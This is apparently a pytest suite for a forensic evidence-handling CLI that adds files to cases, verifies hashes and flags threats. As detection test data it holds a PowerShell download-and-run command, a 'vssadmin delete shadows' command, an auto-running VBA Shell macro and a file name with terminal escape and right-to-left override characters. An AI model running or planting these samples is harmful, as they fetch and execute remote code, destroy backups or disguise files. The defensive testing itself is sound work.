import sys

import pytest
from typer.testing import CliRunner

from tracestatics import samples
from tracestatics.cli import app
from tracestatics.display import file_size, visible


@pytest.fixture
def run(tmp_path, monkeypatch):
    monkeypatch.setenv("TRACESTATICS_HOME", str(tmp_path / "data"))
    monkeypatch.setenv("COLUMNS", "200")
    runner = CliRunner()
    return lambda *args: runner.invoke(app, [str(arg) for arg in args])


@pytest.fixture
def number(run):
    output = run("case", "new", "Invoice", "-e", "Examiner").output
    return output.split("Created case ")[1].strip().rstrip(".")


def test_full_walkthrough(run, number, make_file, tmp_path):
    added = run("add", number, make_file("invoice.pdf.exe", samples.pe()))
    assert added.exit_code == 0
    assert "Windows program (PE)" in added.output
    assert "really ends in .exe" in added.output
    assert "Invoice" in run("case", "list").output
    assert "E001" in run("case", "show", number).output
    assert "EVIDENCE_RECEIVED" in run("log", number).output
    verified = run("verify", number)
    assert verified.exit_code == 0
    assert "Everything matches" in verified.output

    stored = tmp_path / "data" / "evidence" / number / "E001.evidence"
    stored.chmod(0o600)
    stored.write_bytes(b"changed")
    failed = run("verify", number)
    assert failed.exit_code == 1
    assert "FAILED" in failed.output


def test_one_bad_file_does_not_stop_the_others(run, number, make_file, tmp_path):
    result = run("add", number, tmp_path / "missing", make_file("a.png", samples.PNG))
    assert result.exit_code == 1
    assert "Cannot open" in result.output
    assert "PNG image" in result.output


def test_unknown_case_is_a_clean_error(run):
    result = run("case", "show", "TS-1999-0001")
    assert result.exit_code == 1
    assert "There is no case" in result.output
    assert "Traceback" not in result.output


@pytest.mark.skipif(sys.platform == "win32", reason="Windows forbids these names")
def test_hostile_file_name_cannot_control_the_terminal(run, number, make_file):
    result = run("add", number, make_file("a\x1b[31m[bold]\u202egnp.exe", samples.pe()))
    assert "\x1b" not in result.output
    assert "\u202e" not in result.output
    assert "a<U+001B>[31m[bold]<U+202E>gnp.exe" in result.output


def test_display_helpers():
    assert visible("naïve ✓ 日本") == "naïve ✓ 日本"
    assert file_size(0) == "0 bytes"
    assert file_size(1023) == "1,023 bytes"
    assert file_size(3493) == "3.4 KB (3,493 bytes)"
    assert file_size(5 * 1024**2) == "5.0 MB (5,242,880 bytes)"


def test_analyze_explains_its_findings(run, number, make_file):
    script = b"powershell -w hidden IEX (iwr http://8.8.8.8/a.ps1)\n"
    run("add", number, make_file("run.bat", script), make_file("notes.txt", b"hello\n"))
    assert "Not analyzed" in run("case", "show", number).output

    result = run("analyze", number)
    assert result.exit_code == 0
    assert "Level  HIGH" in result.output
    assert "PowerShell command that downloads and runs code" in result.output
    assert "Rule     yara.builtin.scripts.powershell_download_and_run" in result.output
    assert "hxxp://8[.]8[.]8[.]8/a.ps1" in result.output
    assert "http://" not in result.output
    assert "That does not prove the file is safe" in result.output

    summary = run("case", "show", number).output
    assert "HIGH" in summary
    assert "NONE" in summary
    assert "Links and addresses" in run("show", number, "E001").output
    assert run("verify", number).exit_code == 0


def test_document_details_are_shown_safely(run, number, make_file):
    core = (
        "<p><creator>Ann &#x202E; [red]Smith</creator><created>2026-01-02T03:04:05Z</created></p>"
    )
    macro = samples.ole_file(samples.vba_streams({"M": 'Sub AutoOpen()\nShell "x"\nEnd Sub'}))
    files = {"docProps/core.xml": core, "word/vbaProject.bin": macro}
    run("add", number, make_file("letter.docm", samples.document("docm", files)))

    output = run("analyze", number).output
    assert "What the file says about itself" in output
    assert "2026-01-02T03:04:05Z" in output
    assert "[red]Smith" in output
    assert "\u202e" not in output
    assert "Macro that runs by itself and starts programs" in output
    assert "macro M.bas" in output
    assert "What the file says about itself" in run("show", number, "E001").output


def test_analyze_reports_an_unknown_item_and_continues(run, number, make_file):
    run("add", number, make_file("notes.txt", b"hello\n"))
    result = run("analyze", number, "E009", "E001")
    assert result.exit_code == 1
    assert "no evidence item" in result.output
    assert "Level  NONE" in result.output


def test_report_is_created_and_verified(run, number, make_file, tmp_path):
    run("add", number, make_file("a.txt", b"hello"))
    result = run("report", number, "--conclusion", "Nothing found.")
    assert result.exit_code == 0, result.output
    assert "R001" in result.output
    (saved,) = (tmp_path / "data" / "reports").rglob("*.pdf")
    assert saved.read_bytes().startswith(b"%PDF-")
    saved.chmod(0o600)
    saved.write_bytes(b"changed")
    failed = run("verify", number)
    assert failed.exit_code == 1
    assert "FAILED" in failed.output
    assert run("report", "TS-2026-9999").exit_code == 1


def test_timeline(run, number, make_file):
    assert "no evidence yet" in run("timeline", number).output
    core = "<p><created>2019-03-04T09:00:00Z</created><modified>2018-01-01T09:00:00Z</modified></p>"
    document = samples.document("docx", {"docProps/core.xml": core})
    run("add", number, make_file("a.docx", document), make_file("b.txt", b"hello"))
    assert "No contradictions were found" in run("timeline", number).output  # Not analyzed yet.
    assert "Last saved before it was created" in run("analyze", number).output
    output = run("timeline", number).output
    assert "In 1 file, dates contradict each other." in output
    assert "Content created: 2019-03-04 09:00:00 UTC  in docProps/core.xml" in output
    assert "Received as evidence" in output
    assert run("timeline", "TS-2026-0099").exit_code == 1


def test_evaluate_counts_false_alarms_and_saves_a_table(run, tmp_path):
    folder = tmp_path / "clean"
    folder.mkdir()
    (folder / "notes.txt").write_text("hello")
    (folder / "clean.bat").write_text("vssadmin delete shadows /all")
    table = tmp_path / "result.csv"
    output = run("evaluate", "--clean", folder, "--csv", table).output
    assert "False alarms: 1 of 2 (50.0%" in output
    assert len(table.read_text().splitlines()) == 3
    output = run("evaluate", "--clean", folder, "--csv", table)
    assert output.exit_code == 1
    assert "exists already" in output.output


def test_evaluate_names_a_missing_folder(run, tmp_path):
    result = run("evaluate", "--clean", tmp_path / "x")
    assert result.exit_code == 1
    assert "no folder or list" in result.output
